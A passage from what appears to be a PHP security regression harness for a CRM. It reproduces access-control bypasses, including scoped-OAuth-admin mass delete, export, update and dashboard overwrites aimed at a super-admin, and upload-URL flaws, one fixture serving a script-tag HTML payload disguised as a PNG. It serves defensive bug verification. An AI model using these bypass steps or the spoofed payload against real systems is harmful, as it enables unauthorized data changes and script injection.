        $em->getRDBRepository(User::ENTITY_TYPE)->getRelation($superAdmin, 'teams')->relateById($superTeamId);

        $resetDashboardLayout($targetUserId);
        $resetDashboardLayout($superAdminId);

        $tplMassDel = $em->createEntity(DashboardTemplate::ENTITY_TYPE, [
            'name' => 'BUG50 Tpl MassDel',
            'layout' => [(object) ['name' => 'MassDelTab', 'layout' => []]],
        ]);
        $tplMassDelId = $tplMassDel->getId();

        $tplExport = $em->createEntity(DashboardTemplate::ENTITY_TYPE, [
            'name' => 'BUG50 Tpl Export Secret',
            'layout' => [(object) ['name' => 'ExportTab', 'layout' => []]],
        ]);
        $tplExportId = $tplExport->getId();

        $tplUpdate = $em->createEntity(DashboardTemplate::ENTITY_TYPE, [
            'name' => 'BUG50 Tpl Update Orig',
            'layout' => [(object) ['name' => 'UpdateTab', 'layout' => []]],
        ]);
        $tplUpdateId = $tplUpdate->getId();

        $tplDeploy = $em->createEntity(DashboardTemplate::ENTITY_TYPE, [
            'name' => 'BUG50 Tpl Deploy Hijack',
            'layout' => [(object) ['name' => 'Hijacked', 'layout' => []]],
        ]);
        $tplDeployId = $tplDeploy->getId();

        // Mint a real [Account]-scoped OAuth2 Bearer token for the regular admin through
        // Authorize -> AuthorizeComplete -> EntryPoints\Token -> Core\Api\Auth::process().
        $oauthClientInfo = reproCreateOAuthClient($setupApp, 'bug50', [Account::ENTITY_TYPE]);
        $oauthClientId = $oauthClientInfo['client']->getId();
        $scopedAuthCode = reproIssueOAuthAuthCode(
            $applicationParams,
            $oauthClientInfo['identifier'],
            $oauthClientInfo['redirectUri'],
            $regularAdminUserName,
            $password,
            [Account::ENTITY_TYPE],
        );
        $scopedTokenResp = reproCallOAuthToken($applicationParams, [
            'grant_type' => 'authorization_code',
            'client_id' => $oauthClientInfo['identifier'],
            'client_secret' => $oauthClientInfo['secret'],
            'redirect_uri' => $oauthClientInfo['redirectUri'],
            'code' => $scopedAuthCode['code'],
            'code_verifier' => $scopedAuthCode['codeVerifier'],
        ]);
        $scopedAccessToken = is_string($scopedTokenResp['json']['access_token'] ?? null)
            ? $scopedTokenResp['json']['access_token']
            : '';
        if ($scopedTokenResp['status'] !== 200 || $scopedAccessToken === '') {
            throw new RuntimeException(sprintf(
                'BUG-50 setup failed to mint real [Account]-scoped OAuth2 access token (status=%d).',
                $scopedTokenResp['status'],
            ));
        }

        $scopedAdminApp = reproBootBearerOAuthApp($applicationParams, $scopedAccessToken);
        /** @var User $scopedAdminUserObj */
        $scopedAdminUserObj = $scopedAdminApp->getContainer()->getByClass(User::class);
        /** @var Acl $scopedAcl */
        $scopedAcl = $scopedAdminApp->getContainer()->getByClass(Acl::class);
        $scopedSetupOk = $scopedAdminUserObj->getId() === $regularAdminId
            && $scopedAdminUserObj->getScopes() === [Account::ENTITY_TYPE]
            && !$scopedAcl->checkAdmin()
            && $scopedAcl->checkScope(Account::ENTITY_TYPE, Table::ACTION_READ)
            && $readDashboardTabName($targetUserId) === 'Original'
            && $readDashboardTabName($superAdminId) === 'Original';

        // Boot full unrestricted regular admin app & regular non-admin app.
        $fullAdminApp = reproBootAuthenticatedApp($applicationParams, $regularAdminUserName, $password);
        $regularApp = reproBootAuthenticatedApp($applicationParams, $regularUserName, $password);

        // --- Positive Controls on full unrestricted $fullAdminApp ---
        /** @var ServiceContainer $fullAdminRecServices */
        $fullAdminRecServices = $fullAdminApp->getContainer()->get('recordServiceContainer');
        $fullAdminTplSvc = $fullAdminRecServices->get(DashboardTemplate::ENTITY_TYPE);

        try {
            $createdTpl = $fullAdminTplSvc->create(
                (object) [
                    'name' => 'BUG50 PosCtrl Orig',
                    'layout' => [(object) ['name' => 'PosCtrlTab', 'layout' => []]],
                ],
                CreateParams::create(),
            )->getEntity();
            $posCtrlTplId = $createdTpl->getId();

            $readTpl = $fullAdminTplSvc->read($posCtrlTplId, ReadParams::create())->getEntity();
            $updatedTpl = $fullAdminTplSvc->update(
                $posCtrlTplId,
                (object) ['name' => 'BUG50 PosCtrl Updated'],
                UpdateParams::create(),
            )->getEntity();

            $posCtrlCrudOk = $readTpl->get('name') === 'BUG50 PosCtrl Orig'
                && $updatedTpl->get('name') === 'BUG50 PosCtrl Updated';
        } catch (Throwable) {
            $posCtrlCrudOk = false;
        }

        /** @var ExportService $fullAdminExportSvc */
        $fullAdminExportSvc = $fullAdminApp->getInjectableFactory()->create(ExportService::class);
        try {
            $posExpRes = $fullAdminExportSvc->process(
                ExportParams::create(DashboardTemplate::ENTITY_TYPE)
                    ->withFormat('csv')
                    ->withAttributeList(['id', 'name']),
                ExportServiceParams::create(),
            );
            $posExpInner = $posExpRes->getResult();
            if ($posExpInner !== null) {
                $posExportAttId = $posExpInner->getAttachmentId();
                /** @var ?Attachment $posExpAtt */
                $posExpAtt = $em->getRDBRepositoryByClass(Attachment::class)->getById($posExportAttId);
                if ($posExpAtt instanceof Attachment && $fileStorage->exists($posExpAtt)) {
                    $posCtrlExportOk = str_contains($fileStorage->getContents($posExpAtt), 'BUG50 PosCtrl Updated');
                }
            }
        } catch (Throwable) {
            $posCtrlExportOk = false;
        }

        try {
            if ($posCtrlTplId !== null) {
                /** @var DashboardTemplateController $fullAdminCtrl */
                $fullAdminCtrl = $fullAdminApp->getInjectableFactory()->create(DashboardTemplateController::class);
                $fullAdminCtrl->postActionDeployToUsers($makeDeployRequest($posCtrlTplId, [$targetUserId]));
                $tabAfterPosDeploy = $readDashboardTabName($targetUserId);
                $resetDashboardLayout($targetUserId);
                $posCtrlDeployOk = $tabAfterPosDeploy === 'PosCtrlTab'
                    && $readDashboardTabName($targetUserId) === 'Original';

                $fullAdminCtrl->postActionDeployToTeam($makeDeployTeamRequest($posCtrlTplId, $targetTeamId));
                $tabAfterPosTeamDeploy = $readDashboardTabName($targetUserId);
                $resetDashboardLayout($targetUserId);
                $posCtrlDeployTeamOk = $tabAfterPosTeamDeploy === 'PosCtrlTab'
                    && $readDashboardTabName($targetUserId) === 'Original';
            }
        } catch (Throwable) {
            $posCtrlDeployOk = false;
            $posCtrlDeployTeamOk = false;
        }

        /** @var MassActionService $fullAdminMassSvc */
        $fullAdminMassSvc = $fullAdminApp->getInjectableFactory()->create(MassActionService::class);
        try {
            if ($posCtrlTplId !== null) {
                $fullAdminMassSvc->process(
                    DashboardTemplate::ENTITY_TYPE,
                    'delete',
                    MassActionServiceParams::create(
                        MassActionParams::createWithIds(DashboardTemplate::ENTITY_TYPE, [$posCtrlTplId]),
                    )->withIsIdle(false),
                    (object) [],
                );
                $posDelQ = $em->getQueryBuilder()
                    ->select(['deleted'])
                    ->from(DashboardTemplate::ENTITY_TYPE)
                    ->where(['id' => $posCtrlTplId])
                    ->withDeleted()
                    ->build();
                $posCtrlMassDelOk = (bool) $em->getQueryExecutor()->execute($posDelQ)->fetchColumn();
            }
        } catch (Throwable) {
            $posCtrlMassDelOk = false;
        }

        // --- Vector A1: Scoped-Admin MassAction delete on $tplMassDel ---
        /** @var MassActionService $scopedMassSvc */
        $scopedMassSvc = $scopedAdminApp->getInjectableFactory()->create(MassActionService::class);
        try {
            $scopedMassSvc->process(
                DashboardTemplate::ENTITY_TYPE,
                'delete',
                MassActionServiceParams::create(
                    MassActionParams::createWithIds(DashboardTemplate::ENTITY_TYPE, [$tplMassDelId]),
                )->withIsIdle(false),
                (object) [],
            );
        } catch (Forbidden) {
            $a1MassDelThrewForbidden = true;
        }
        $a1DelQ = $em->getQueryBuilder()
            ->select(['deleted'])
            ->from(DashboardTemplate::ENTITY_TYPE)
            ->where(['id' => $tplMassDelId])
            ->withDeleted()
            ->build();
        $a1MassDelDeleted = !$a1MassDelThrewForbidden || (bool) $em->getQueryExecutor()->execute($a1DelQ)->fetchColumn();

        // --- Vector A2: Scoped-Admin Export on DashboardTemplate ---
        /** @var ExportService $scopedExportSvc */
        $scopedExportSvc = $scopedAdminApp->getInjectableFactory()->create(ExportService::class);
        try {
            $scopedExpRes = $scopedExportSvc->process(
                ExportParams::create(DashboardTemplate::ENTITY_TYPE)
                    ->withFormat('csv')
                    ->withAttributeList(['id', 'name']),
                ExportServiceParams::create(),
            );
            $scopedExpInner = $scopedExpRes->getResult();
            if ($scopedExpInner !== null) {
                $scopedExportAttId = $scopedExpInner->getAttachmentId();
                /** @var ?Attachment $scopedExpAtt */
                $scopedExpAtt = $em->getRDBRepositoryByClass(Attachment::class)->getById($scopedExportAttId);
                if ($scopedExpAtt instanceof Attachment && $fileStorage->exists($scopedExpAtt)) {
                    $a2ExportLeaked = str_contains($fileStorage->getContents($scopedExpAtt), 'BUG50 Tpl Export Secret');
                }
            }
        } catch (Forbidden) {
            $a2ExportThrewForbidden = true;
        }

        // --- Vector A3: Scoped-Admin Record\Service::update() on $tplUpdate ---
        /** @var ServiceContainer $scopedRecServices */
        $scopedRecServices = $scopedAdminApp->getContainer()->get('recordServiceContainer');
        $scopedTplSvc = $scopedRecServices->get(DashboardTemplate::ENTITY_TYPE);
        try {
            $scopedTplSvc->update(
                $tplUpdateId,
                (object) ['name' => 'BUG50 Tampered By Scoped'],
                UpdateParams::create(),
            );
        } catch (Forbidden) {
            $a3UpdateThrewForbidden = true;
        }
        $a3NameQ = $em->getQueryBuilder()
            ->select(['name'])
            ->from(DashboardTemplate::ENTITY_TYPE)
            ->where(['id' => $tplUpdateId])
            ->build();
        $a3NameAfter = $em->getQueryExecutor()->execute($a3NameQ)->fetchColumn();
        $a3UpdateMutated = !$a3UpdateThrewForbidden || $a3NameAfter !== 'BUG50 Tpl Update Orig';

        // --- Contrast / Regression Guard: Scoped-Admin Controller checkAccess() must remain blocked ---
        try {
            /** @var DashboardTemplateController $scopedCtrl */
            $scopedCtrl = $scopedAdminApp->getInjectableFactory()->create(DashboardTemplateController::class);
            $scopedCtrl->postActionDeployToUsers($makeDeployRequest($tplDeployId, [$targetUserId]));
        } catch (Forbidden) {
            $a4CtrlDeployThrewForbidden = true;
        }
        $a4TabAfter = $readDashboardTabName($targetUserId);
        $a4CtrlDeployOverwrote = !$a4CtrlDeployThrewForbidden || $a4TabAfter !== 'Original';
        if ($a4TabAfter !== 'Original') {
            $resetDashboardLayout($targetUserId);
        }

        // --- Vector A4 (users + team): Scoped-Admin DashboardService::deployTemplateToUsers() & deployTemplateToTeam() ---
        /** @var DashboardService $scopedDashSvc */
        $scopedDashSvc = $scopedAdminApp->getInjectableFactory()->create(DashboardService::class);
        try {
            $scopedDashSvc->deployTemplateToUsers($tplDeployId, [$targetUserId]);
        } catch (Forbidden) {
            $a4ScopedSvcDeployThrewForbidden = true;
        }
        $a4SvcTabAfter = $readDashboardTabName($targetUserId);
        $a4ScopedSvcDeployOverwrote = !$a4ScopedSvcDeployThrewForbidden || $a4SvcTabAfter !== 'Original';
        if ($a4SvcTabAfter !== 'Original') {
            $resetDashboardLayout($targetUserId);
        }

        try {
            $scopedDashSvc->deployTemplateToTeam($tplDeployId, $targetTeamId);
        } catch (Throwable $e) {
            if ($e instanceof Forbidden) {
                $a4TeamScopedSvcDeployThrewForbidden = true;
            } else {
                throw $e;
            }
        }
        $a4TeamTabAfter = $readDashboardTabName($targetUserId);
        $a4TeamScopedSvcDeployOverwrote = !$a4TeamScopedSvcDeployThrewForbidden || $a4TeamTabAfter !== 'Original';
        if ($a4TeamTabAfter !== 'Original') {
            $resetDashboardLayout($targetUserId);
        }

        // --- Vector B1 (users + team): Regular non-admin DashboardService::deployTemplateToUsers() & deployTemplateToTeam() ---
        /** @var DashboardService $regDashSvc */
        $regDashSvc = $regularApp->getInjectableFactory()->create(DashboardService::class);
        try {
            $regDashSvc->deployTemplateToUsers($tplDeployId, [$targetUserId]);
        } catch (Forbidden) {
            $b1RegDeployThrewForbidden = true;
        }
        $b1TabAfter = $readDashboardTabName($targetUserId);
        $b1RegDeployOverwrote = !$b1RegDeployThrewForbidden || $b1TabAfter !== 'Original';
        if ($b1TabAfter !== 'Original') {
            $resetDashboardLayout($targetUserId);
        }

        try {
            $regDashSvc->deployTemplateToTeam($tplDeployId, $targetTeamId);
        } catch (Throwable $e) {
            if ($e instanceof Forbidden) {
                $b1TeamRegDeployThrewForbidden = true;
            } else {
                throw $e;
            }
        }
        $b1TeamTabAfter = $readDashboardTabName($targetUserId);
        $b1TeamRegDeployOverwrote = !$b1TeamRegDeployThrewForbidden || $b1TeamTabAfter !== 'Original';
        if ($b1TeamTabAfter !== 'Original') {
            $resetDashboardLayout($targetUserId);
        }

        // --- Vector B2 (users + team): Full regular admin Controller postActionDeployToUsers() & postActionDeployToTeam() targeting SuperAdmin ---
        /** @var DashboardTemplateController $fullAdminDeployCtrl */
        $fullAdminDeployCtrl = $fullAdminApp->getInjectableFactory()->create(DashboardTemplateController::class);
        try {
            $fullAdminDeployCtrl->postActionDeployToUsers($makeDeployRequest($tplDeployId, [$superAdminId]));
        } catch (Forbidden) {
            $b2SuperDeployThrewForbidden = true;
        }
        $b2TabAfter = $readDashboardTabName($superAdminId);
        $b2SuperDeployOverwrote = !$b2SuperDeployThrewForbidden || $b2TabAfter !== 'Original';
        if ($b2TabAfter !== 'Original') {
            $resetDashboardLayout($superAdminId);
        }

        // For team deployment, either rejecting with Forbidden OR silently skipping SuperAdmin members while preserving
        // SuperAdmin's Preferences.dashboardLayout intact is valid security enforcement.
        try {
            $fullAdminDeployCtrl->postActionDeployToTeam($makeDeployTeamRequest($tplDeployId, $superTeamId));
        } catch (Forbidden) {
            $b2TeamSuperDeployThrewForbidden = true;
        }
        $b2TeamTabAfter = $readDashboardTabName($superAdminId);
        $b2TeamSuperDeployOverwrote = $b2TeamTabAfter !== 'Original';
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $targetTeamId, $superTeamId): void {
                foreach ([$targetTeamId, $superTeamId] as $tid) {
                    if ($tid === null) {
                        continue;
                    }
                    $t = $em->getEntityById(Team::ENTITY_TYPE, $tid);
                    if ($t !== null) {
                        $em->removeEntity($t);
                    }
                }
            },
            static function () use ($em, $fileStorage, $posExportAttId, $scopedExportAttId): void {
                foreach ([$posExportAttId, $scopedExportAttId] as $attId) {
                    if ($attId === null) {
                        continue;
                    }
                    $attQuery = $em->getQueryBuilder()
                        ->select()
                        ->from(Attachment::ENTITY_TYPE)
                        ->where(['id' => $attId])
                        ->withDeleted()
                        ->build();
                    $att = $em->getRDBRepositoryByClass(Attachment::class)
                        ->clone($attQuery)
                        ->findOne();
                    if ($att instanceof Attachment) {
                        if (!$att->get('deleted')) {
                            $em->removeEntity($att);
                        }
                        if ($fileStorage->exists($att)) {
                            $fileStorage->unlink($att);
                        }
                    }
                }
            },
            static function () use ($em, $tplMassDelId, $tplExportId, $tplUpdateId, $tplDeployId, $posCtrlTplId): void {
                foreach ([$tplMassDelId, $tplExportId, $tplUpdateId, $tplDeployId, $posCtrlTplId] as $tid) {
                    if ($tid === null) {
                        continue;
                    }
                    $t = $em->getEntityById(DashboardTemplate::ENTITY_TYPE, $tid);
                    if ($t !== null) {
                        $em->removeEntity($t);
                    }
                }
            },
            static function () use ($em, $oauthClientId): void {
                if ($oauthClientId === null) {
                    return;
                }
                foreach (
                    [
                        OAuthAccessToken::ENTITY_TYPE,
                        OAuthRefreshToken::ENTITY_TYPE,
                        OAuthAuthorizationCode::ENTITY_TYPE,
                        OAuthClientSecret::ENTITY_TYPE,
                    ] as $oauthEntityType
                ) {
                    $delOAuth = $em->getQueryBuilder()
                        ->delete()
                        ->from($oauthEntityType)
                        ->where(['clientId' => $oauthClientId])
                        ->build();
                    $em->getQueryExecutor()->execute($delOAuth);
                }
                $oauthClient = $em->getEntityById(OAuthClient::ENTITY_TYPE, $oauthClientId);
                if ($oauthClient !== null) {
                    $em->removeEntity($oauthClient);
                }
            },
            static function () use ($em, $superAdminId, $regularAdminId, $regularUserId, $targetUserId): void {
                foreach ([$superAdminId, $regularAdminId, $regularUserId, $targetUserId] as $uid) {
                    if ($uid === null) {
                        continue;
                    }
                    $delPrefs = $em->getQueryBuilder()
                        ->delete()
                        ->from(Preferences::ENTITY_TYPE)
                        ->where(['id' => $uid])
                        ->build();
                    $em->getQueryExecutor()->execute($delPrefs);

                    $u = $em->getEntityById(User::ENTITY_TYPE, $uid);
                    if ($u !== null) {
                        $em->removeEntity($u);
                    }
                }
            },
            static function () use ($em, $regularUserName, $targetUserName): void {
                foreach ([$regularUserName . '_role', $targetUserName . '_role'] as $roleName) {
                    $r = $em->getRDBRepositoryByClass(Role::class)
                        ->where(['name' => $roleName])
                        ->findOne();
                    if ($r !== null) {
                        $em->removeEntity($r);
                    }
                }
            },
        );
    }

    $ctrlScopedContrastOk = $a4CtrlDeployThrewForbidden && !$a4CtrlDeployOverwrote;
    $allPosCtrlsOk = $scopedSetupOk
        && $posCtrlCrudOk
        && $posCtrlExportOk
        && $posCtrlDeployOk
        && $posCtrlDeployTeamOk
        && $posCtrlMassDelOk
        && $ctrlScopedContrastOk;

    $anyReproduced = $a1MassDelDeleted
        || $a2ExportLeaked
        || !$a2ExportThrewForbidden
        || $a3UpdateMutated
        || $a4ScopedSvcDeployOverwrote
        || $a4TeamScopedSvcDeployOverwrote
        || $b1RegDeployOverwrote
        || $b1TeamRegDeployOverwrote
        || $b2SuperDeployOverwrote
        || $b2TeamSuperDeployOverwrote;

    if (!$allPosCtrlsOk) {
        $status = 'ERROR';
    } elseif ($anyReproduced) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_50_ID,
        'status' => $status,
        'expected' => 'Scoped-admin setup pins OAuth2 scopes=[Account] with checkAdmin()===false, full unrestricted admin '
            . 'CRUD/Export/DeployToUsers/DeployToTeam/MassDelete succeed, and Controller checkAccess() rejects scoped-admin (controls); '
            . 'scoped-admin MassDelete, Export, Update, and Dashboard\Service::deployTemplateToUsers()/deployTemplateToTeam(), '
            . 'regular non-admin deployTemplateToUsers()/deployTemplateToTeam(), and regular-admin Controller::postActionDeployToUsers()/'
            . 'postActionDeployToTeam() targeting SuperAdmin must all block unauthorized overwrites and preserve DB state.',
        'actual' => sprintf(
            'ctrls(scopedSetup=%s, crud=%s, export=%s, deploy=%s, deployTeam=%s, massDel=%s, ctrlGuard=%s); '
            . 'A1_massDel=%s A2_export=%s A3_update=%s A4_svcDeploy=%s A4_teamDeploy=%s '
            . 'B1_regDeploy=%s B1_teamDeploy=%s B2_ctrlSuperDeploy=%s B2_teamSuperDeploy=%s.',
            $scopedSetupOk ? 'YES' : 'NO',
            $posCtrlCrudOk ? 'YES' : 'NO',
            $posCtrlExportOk ? 'YES' : 'NO',
            $posCtrlDeployOk ? 'YES' : 'NO',
            $posCtrlDeployTeamOk ? 'YES' : 'NO',
            $posCtrlMassDelOk ? 'YES' : 'NO',
            $ctrlScopedContrastOk ? 'YES' : 'NO',
            $a1MassDelDeleted ? 'REPRO' : 'BLOCKED',
            ($a2ExportLeaked || !$a2ExportThrewForbidden) ? 'REPRO' : 'BLOCKED',
            $a3UpdateMutated ? 'REPRO' : 'BLOCKED',
            $a4ScopedSvcDeployOverwrote ? 'REPRO' : 'BLOCKED',
            $a4TeamScopedSvcDeployOverwrote ? 'REPRO' : 'BLOCKED',
            $b1RegDeployOverwrote ? 'REPRO' : 'BLOCKED',
            $b1TeamRegDeployOverwrote ? 'REPRO' : 'BLOCKED',
            $b2SuperDeployOverwrote ? 'REPRO' : 'BLOCKED',
            $b2TeamSuperDeployOverwrote ? 'REPRO' : 'BLOCKED',
        ),
        'evidence' => [
            'scopedSetupOk' => $scopedSetupOk,
            'posCtrlCrudOk' => $posCtrlCrudOk,
            'posCtrlExportOk' => $posCtrlExportOk,
            'posCtrlDeployOk' => $posCtrlDeployOk,
            'posCtrlDeployTeamOk' => $posCtrlDeployTeamOk,
            'posCtrlMassDelOk' => $posCtrlMassDelOk,
            'a1MassDelThrewForbidden' => $a1MassDelThrewForbidden,
            'a1MassDelDeleted' => $a1MassDelDeleted,
            'a2ExportThrewForbidden' => $a2ExportThrewForbidden,
            'a2ExportLeaked' => $a2ExportLeaked,
            'a3UpdateThrewForbidden' => $a3UpdateThrewForbidden,
            'a3UpdateMutated' => $a3UpdateMutated,
            'a4CtrlDeployThrewForbidden' => $a4CtrlDeployThrewForbidden,
            'a4CtrlDeployOverwrote' => $a4CtrlDeployOverwrote,
            'a4ScopedSvcDeployThrewForbidden' => $a4ScopedSvcDeployThrewForbidden,
            'a4ScopedSvcDeployOverwrote' => $a4ScopedSvcDeployOverwrote,
            'a4TeamScopedSvcDeployThrewForbidden' => $a4TeamScopedSvcDeployThrewForbidden,
            'a4TeamScopedSvcDeployOverwrote' => $a4TeamScopedSvcDeployOverwrote,
            'b1RegDeployThrewForbidden' => $b1RegDeployThrewForbidden,
            'b1RegDeployOverwrote' => $b1RegDeployOverwrote,
            'b1TeamRegDeployThrewForbidden' => $b1TeamRegDeployThrewForbidden,
            'b1TeamRegDeployOverwrote' => $b1TeamRegDeployOverwrote,
            'b2SuperDeployThrewForbidden' => $b2SuperDeployThrewForbidden,
            'b2SuperDeployOverwrote' => $b2SuperDeployOverwrote,
            'b2TeamSuperDeployThrewForbidden' => $b2TeamSuperDeployThrewForbidden,
            'b2TeamSuperDeployOverwrote' => $b2TeamSuperDeployOverwrote,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-51:
 *   `Tools\Attachment\UploadUrlService::uploadImage()` persists the raw URL string as `attachment.name`,
 *   compares `Content-Type` case-sensitively against `app.image.allowedFileTypeList`, omits
 *   `Checker::checkTypeImage()` on uploaded bytes, and never sanitizes or truncates filenames to `<= 255` bytes:
 *   - V1 (query-string CDN URL `pic.png?w=400&sig=abc`): raw URL breaks `pathinfo(..., PATHINFO_EXTENSION)`,
 *     causing `Dompdf\ImageSourceProvider::get()` to silently drop the image (`null`) and `Service::copy()`
 *     into `FieldType::IMAGE` to fail `checkTypeImage()`.
 *   - V2 (extensionless CDN URL `/avatar/42`): missing extension causes `Dompdf\ImageSourceProvider::get()`
 *     and `Service::copy()` into `FieldType::IMAGE` to fail.
 *   - V3 (CDN transcoded uppercase MIME `IMAGE/PNG; charset=binary` on `photo.jpg?format=png`):
 *     case-sensitive allowlist check throws `ErrorSilent("Bad image data.")` and fails to replace `.jpg` with `.png`.
 *   - V4 (long >255-byte presigned URL): raw URL exceeds `attachment.name VARCHAR(255)` causing DB failure
 *     or broken truncation.
 *   - V5 (spoofed HTML payload served with `Content-Type: image/png`): accepted and persisted into MariaDB
 *     because `Checker::checkTypeImage()` is never invoked on `uploadImage()`.
 *   - V6 (persisted spoofed HTML bytes disguised as `.png`): `Dompdf\ImageSourceProvider::get()` loads the
 *     `Attachment` without in-memory `contents`, so `10.1.4` skips `finfo` sniffing and returns `data:image/png;base64,<HTML>`.
 *
 * @return array<string, mixed>
 */
function runBug51UploadUrlRawFilenameCopyDompdfAndVarcharOverflow(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_51_ID];
    if (!extension_loaded('fileinfo') || !class_exists(\finfo::class) || !defined('FILEINFO_MIME_TYPE')) {
        return [
            'bugId' => BUG_51_ID,
            'status' => 'ERROR',
            'expected' => 'PHP ext-fileinfo (\\finfo / FILEINFO_MIME_TYPE) is required for BUG-51 V5/V6 MIME sniffing verification.',
            'actual' => 'ext-fileinfo is unavailable in the active PHP runtime; Attachment\\Checker silently skips MIME sniffing without it.',
            'evidence' => [
                'extFileinfoLoaded' => extension_loaded('fileinfo'),
                'finfoClassExists' => class_exists(\finfo::class),
                'fileinfoConstDefined' => defined('FILEINFO_MIME_TYPE'),
            ],
            'sourceFile' => $sourceFile,
        ];
    }
    $validPngBytes = base64_decode(
        'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=',
        true,
    );
    if (!is_string($validPngBytes) || $validPngBytes === '') {
        throw new RuntimeException('BUG-51 setup failed: could not decode 1x1 PNG fixture.');
    }
    $expectedDataUri = 'data:image/png;base64,' . base64_encode($validPngBytes);

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
    $adminInjectableFactory = $adminApp->getInjectableFactory();
    /** @var FileStorageManager $fileStorageManager */
    $fileStorageManager = $adminApp->getContainer()->get('fileStorageManager');
    /** @var HostCheck $realHostCheck */
    $realHostCheck = $adminInjectableFactory->create(HostCheck::class);

    $uploadDir = 'data/upload';
    /** @var array<string, true> $uploadFilesBefore */
    $uploadFilesBefore = [];
    if (is_dir($uploadDir)) {
        $entries = scandir($uploadDir);
        if (is_array($entries)) {
            foreach ($entries as $entry) {
                if ($entry !== '.' && $entry !== '..') {
                    $uploadFilesBefore[$entry] = true;
                }
            }
        }
    }

    /** @var list<string> $createdAttachmentIds */
    $createdAttachmentIds = [];
    $httpRequestCount = 0;
    /** @var list<HttpClientOptions> $capturedHttpOptions */
    $capturedHttpOptions = [];
    $recordHttpRequest = static function () use (&$httpRequestCount): void {
        $httpRequestCount++;
    };
    $recordHttpOptions = static function (HttpClientOptions $options) use (&$capturedHttpOptions): void {
        $capturedHttpOptions[] = $options;
    };

    /**
     * Builds real UploadUrlService with ONLY the external HTTP transport boundary stubbed
     * (UrlCheck allowlists cdn.example.test and delegates all other hosts to real HostCheck,
     * while capturing every HttpClientOptions passed to ClientFactory::create() to verify SSRF/stream flags).
     *
     * @param array<string, array{contentType: string, body: string}> $routeTable
     */
    $buildUploadUrlService = static function (array $routeTable) use (
        $adminInjectableFactory,
        $realHostCheck,
        $recordHttpRequest,
        $recordHttpOptions,
    ): UploadUrlService {
        $urlCheck = new class ($realHostCheck) extends UrlCheck {
            public function isUrlAndNotInternal(string $url): bool
            {
                if (str_starts_with($url, 'https://cdn.example.test/')) {
                    return true;
                }

                return parent::isUrlAndNotInternal($url);
            }
        };

        $httpClientFactory = new class ($adminInjectableFactory, $urlCheck, $routeTable, $recordHttpRequest, $recordHttpOptions) extends HttpClientFactory {
            /**
             * @param array<string, array{contentType: string, body: string}> $routeTable
             * @param \Closure(): void $onRequest
             * @param \Closure(HttpClientOptions): void $onCreate
             */
            public function __construct(
                \Espo\Core\InjectableFactory $injectableFactory,
                private UrlCheck $boundUrlCheck,
                private array $routeTable,
                private \Closure $onRequest,
                private \Closure $onCreate,
            ) {
                parent::__construct($injectableFactory);
            }

            public function create(HttpClientOptions $options): HttpClientInstance
            {
                ($this->onCreate)($options);

                return new class ($options, $this->boundUrlCheck, $this->routeTable, $this->onRequest) extends HttpClientInstance {
                    /**
                     * @param array<string, array{contentType: string, body: string}> $routeTable
                     * @param \Closure(): void $onRequest
                     */
                    public function __construct(
                        HttpClientOptions $options,
                        UrlCheck $urlCheck,
                        private array $routeTable,
                        private \Closure $onRequest,
                    ) {
                        parent::__construct($options, $urlCheck);
                    }

                    public function send(RequestInterface $request): ResponseInterface
                    {
                        ($this->onRequest)();
                        $uri = (string) $request->getUri();

                        if (!isset($this->routeTable[$uri])) {
                            return new GuzzlePsr7Response(404, ['Content-Type' => 'text/plain'], 'not found');
                        }

                        $entry = $this->routeTable[$uri];

                        return new GuzzlePsr7Response(
                            200,
                            ['Content-Type' => $entry['contentType']],
                            $entry['body'],
                        );
                    }
                };
            }
        };

        $binding = BindingContainerBuilder::create()
            ->bindInstance(UrlCheck::class, $urlCheck)
            ->bindInstance(HttpClientFactory::class, $httpClientFactory)
            ->build();

        return $adminInjectableFactory->createWithBinding(UploadUrlService::class, $binding);
    };

    $cleanUrl = 'https://cdn.example.test/clean-avatar.png';
    $v1QueryUrl = 'https://cdn.example.test/avatars/pic.png?w=400&sig=abc';
    $v2ExtlessUrl = 'https://cdn.example.test/avatar/42';
    $v3CdnTranscodeUrl = 'https://cdn.example.test/photo.jpg?format=png';
    $v4LongPresignedUrl = 'https://cdn.example.test/assets/' . str_repeat('a', 260) . '.png?X-Amz-Signature=' . str_repeat('f', 64);
    $v5SpoofedHtmlUrl = 'https://cdn.example.test/spoofed.png';

    $routeTable = [
        $cleanUrl => ['contentType' => 'image/png', 'body' => $validPngBytes],
        $v1QueryUrl => ['contentType' => 'image/png', 'body' => $validPngBytes],
        $v2ExtlessUrl => ['contentType' => 'image/png', 'body' => $validPngBytes],
        $v3CdnTranscodeUrl => ['contentType' => 'IMAGE/PNG; charset=binary', 'body' => $validPngBytes],
        $v4LongPresignedUrl => ['contentType' => 'image/png', 'body' => $validPngBytes],
        $v5SpoofedHtmlUrl => ['contentType' => 'image/png', 'body' => '<html><script>alert(1)</script></html>'],
    ];

    $avatarFieldData = new AttachmentFieldData('avatar', null, User::ENTITY_TYPE);

    try {
        $uploadUrlService = $buildUploadUrlService($routeTable);
        /** @var AttachmentToolService $copyService */
        $copyService = $adminInjectableFactory->create(AttachmentToolService::class);
        /** @var DompdfImageSourceProvider $imageSourceProvider */
        $imageSourceProvider = $adminInjectableFactory->create(DompdfImageSourceProvider::class);

        // Positive control P0: clean external .png URL succeeds end-to-end (DB + copy() + Dompdf).
        $p0Ok = false;
        $p0Error = null;
        try {
            $p0Att = $uploadUrlService->uploadImage($cleanUrl, $avatarFieldData);
            $createdAttachmentIds[] = $p0Att->getId();
            $p0Copied = $copyService->copy($p0Att->getId(), $avatarFieldData);
            $createdAttachmentIds[] = $p0Copied->getId();
            $p0Dompdf = $imageSourceProvider->get($p0Att->getId(), true);
            $p0Bytes = $fileStorageManager->getContents($p0Copied);
            $p0Ok = $p0Dompdf === $expectedDataUri
                && $p0Bytes === $validPngBytes
                && $p0Att->getType() === 'image/png';
        } catch (Throwable $e) {
            $p0Error = $e::class . ': ' . $e->getMessage();
        }

